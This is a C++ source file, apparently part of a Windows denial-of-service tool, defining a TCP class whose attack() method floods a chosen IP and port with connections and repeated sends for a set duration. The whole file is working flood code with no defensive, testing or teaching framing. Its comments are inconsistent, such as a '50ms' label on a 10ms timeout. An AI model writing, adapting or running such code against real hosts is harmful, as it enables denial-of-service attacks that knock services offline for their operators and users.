#include "TCP.h"
#include <iostream>
#include <chrono>
#include <winsock2.h>
#include <ws2tcpip.h>

#pragma comment(lib, "ws2_32.lib")

TCP::TCP(const std::string& target, int port, int duration) : target(target), port(port), duration(duration) {
}


void TCP::attack() {
    auto start_time = std::chrono::steady_clock::now();
    while (true) {
        auto current_time = std::chrono::steady_clock::now();
        auto elapsed_time = std::chrono::duration_cast<std::chrono::seconds>(current_time - start_time).count();
        if (elapsed_time >= duration) {
            break;
        }
        SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (sock == INVALID_SOCKET) {
            std::cerr << "Socket creation failed: " << WSAGetLastError() << std::endl;
            continue;
        }

        u_long mode = 1; // Non-blocking mode
        ioctlsocket(sock, FIONBIO, &mode);

        struct sockaddr_in server_addr;
        server_addr.sin_family = AF_INET;
        server_addr.sin_port = htons(port);
        inet_pton(AF_INET, target.c_str(), &server_addr.sin_addr);

        int retries = 0;
        bool connected = false;

        while (!connected && std::chrono::duration_cast<std::chrono::seconds>(std::chrono::steady_clock::now() - start_time).count() < duration) {
            int result = connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr));
            if (result == SOCKET_ERROR) {
                int error = WSAGetLastError();
                if (error == WSAEWOULDBLOCK || error == WSAEALREADY || error == WSAEINVAL) {
                    // Connection is still in progress
                    fd_set writeSet;
                    FD_ZERO(&writeSet);
                    FD_SET(sock, &writeSet);

                    timeval timeout;
                    timeout.tv_sec = 0;
                    timeout.tv_usec = 50000; // 50ms timeout

                    int selectResult = select(0, NULL, &writeSet, NULL, &timeout);
                    if (selectResult > 0 && FD_ISSET(sock, &writeSet)) {
                        connected = true;
                    }
                    else if (++retries > maxRetries) {
                        break;
                    }
                }
                else {
                    break;
                }
            }
            else {
                connected = true;
            }
        }

        if (connected) {
            while (true && std::chrono::duration_cast<std::chrono::seconds>(std::chrono::steady_clock::now() - start_time).count() < duration) {
                // send on non blocking
                int sendResult = send(sock, message, messageSize, 0);
                send(sock, message, sizeof(message), 0);
                send(sock, message, sizeof(message), 0);
                send(sock, message, sizeof(message), 0);
                send(sock, message, sizeof(message), 0);
                if (sendResult == SOCKET_ERROR) {
                    int error = WSAGetLastError();
                    if (error == WSAEWOULDBLOCK) {
                        fd_set writeSet;
                        FD_ZERO(&writeSet);
                        FD_SET(sock, &writeSet);

                        timeval timeout;
                        timeout.tv_sec = 0;
                        timeout.tv_usec = 10000; // 50ms timeout

                        select(0, NULL, &writeSet, NULL, &timeout);
                    }
                    else {
                        break;
                    }
                }
                else {
                    // Optionally print the amount of data sent
                    // std::cout << "Sent " << sendResult << " bytes" << std::endl;
                }
            }
        }

        closesocket(sock);
    }
}